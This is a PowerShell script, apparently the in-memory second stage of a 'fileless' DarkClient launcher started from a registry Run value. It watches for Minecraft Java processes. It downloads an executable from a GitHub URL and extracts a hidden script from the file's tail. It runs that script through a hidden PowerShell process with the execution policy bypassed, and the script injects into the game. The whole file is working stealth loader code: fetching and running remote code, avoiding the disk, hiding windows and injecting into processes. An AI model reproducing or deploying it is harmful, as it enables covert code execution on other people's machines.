# dcwatch.ps1 -- hosted stage 2 for the fileless DarkClient launcher.
# Never saved to disk: the Run value downloads this text and runs it in memory.
$ErrorActionPreference = 'Continue'
$ExeUrl = 'https://github.com/Beastboyshubv/aeeeee/raw/refs/heads/main/DarkClient_stdin.exe'
$SettleSeconds = 8
$RetrySeconds = 45
$PollSeconds = 2

[System.Net.ServicePointManager]::SecurityProtocol = [System.Net.SecurityProtocolType]::Tls12

$created = $false
$mutex = [System.Threading.Mutex]::new($true, 'Local\DCWatch', [ref]$created)
if (-not $created) { return }

function Get-Loader {
    try {
        $request = [System.Net.HttpWebRequest]::Create($ExeUrl)
        $response = $request.GetResponse()
        $stream = New-Object System.IO.MemoryStream
        $response.GetResponseStream().CopyTo($stream)
        $response.Close()
        $bytes = $stream.ToArray()
        if ($bytes.Length -lt 1024) { return $null }
        $magic = [System.Text.Encoding]::ASCII.GetString($bytes, $bytes.Length - 8, 8)
        if ($magic -ne 'DCSTDIN1') { return $null }
        $size = [BitConverter]::ToInt32($bytes, $bytes.Length - 12)
        if ($size -le 0 -or $size -gt 200000 -or $size -gt $bytes.Length - 12) { return $null }
        return [System.Text.Encoding]::UTF8.GetString($bytes, $bytes.Length - 12 - $size, $size)
    } catch {
        return $null
    }
}

function Invoke-Injector([int]$GamePid) {
    $loader = Get-Loader
    if (-not $loader) { return $false }

    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe'
    $psi.Arguments = '-NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command -'
    $psi.UseShellExecute = $false
    $psi.CreateNoWindow = $true
    $psi.RedirectStandardInput = $true
    $psi.RedirectStandardError = $true
    $psi.RedirectStandardOutput = $true

    $oldUrl = $env:DARKCLIENT_URL
    $oldPid = $env:DARKCLIENT_PID
    $env:DARKCLIENT_URL = $ExeUrl
    $env:DARKCLIENT_PID = [string]$GamePid

    try {
        $child = [System.Diagnostics.Process]::Start($psi)
        $stdout = $child.StandardOutput.ReadToEndAsync()
        $stderr = $child.StandardError.ReadToEndAsync()
        $child.StandardInput.Write($loader)
        $child.StandardInput.Close()
        $exited = $child.WaitForExit(120000)
        if (-not $exited) {
            try { $child.Kill() } catch {}
            return $false
        }
        try { [void]$stdout.Result; [void]$stderr.Result } catch {}
        return ($child.ExitCode -eq 0)
    } catch {
        return $false
    } finally {
        if ($null -eq $oldUrl) { Remove-Item Env:DARKCLIENT_URL -ErrorAction SilentlyContinue }
        else { $env:DARKCLIENT_URL = $oldUrl }
        if ($null -eq $oldPid) { Remove-Item Env:DARKCLIENT_PID -ErrorAction SilentlyContinue }
        else { $env:DARKCLIENT_PID = $oldPid }
    }
}

$seen = @{}
$injected = @{}
$lastAttempt = @{}

while ($true) {
    $javas = @(Get-Process -Name javaw,java -ErrorAction SilentlyContinue)
    $alive = @{}
    foreach ($java in $javas) { $alive[$java.Id] = $true }

    foreach ($game in @($javas | Where-Object { $_.MainWindowHandle -ne 0 })) {
        $id = $game.Id
        if ($injected.ContainsKey($id)) { continue }

        $command = $null
        try {
            $proc = Get-CimInstance Win32_Process -Filter ("ProcessId=" + $id) -ErrorAction Stop
            if ($proc) { $command = [string]$proc.CommandLine }
        } catch {}

        $isMinecraft = ($command -match 'net\.minecraft\.client\.main\.Main|net\.fabricmc\.loader|fabricmc') -or
                       ($game.MainWindowTitle -match 'Minecraft')
        if (-not $isMinecraft) { continue }

        if (-not $seen.ContainsKey($id)) { $seen[$id] = Get-Date }
        if (((Get-Date) - $seen[$id]).TotalSeconds -lt $SettleSeconds) { continue }
        if ($lastAttempt.ContainsKey($id) -and
            ((Get-Date) - $lastAttempt[$id]).TotalSeconds -lt $RetrySeconds) { continue }
        $lastAttempt[$id] = Get-Date

        if (Invoke-Injector -GamePid $id) {
            $injected[$id] = $true
        }
    }

    foreach ($id in @($seen.Keys)) {
        if (-not $alive.ContainsKey($id)) {
            $seen.Remove($id)
            $injected.Remove($id)
            $lastAttempt.Remove($id)
        }
    }
    Start-Sleep -Seconds $PollSeconds
}
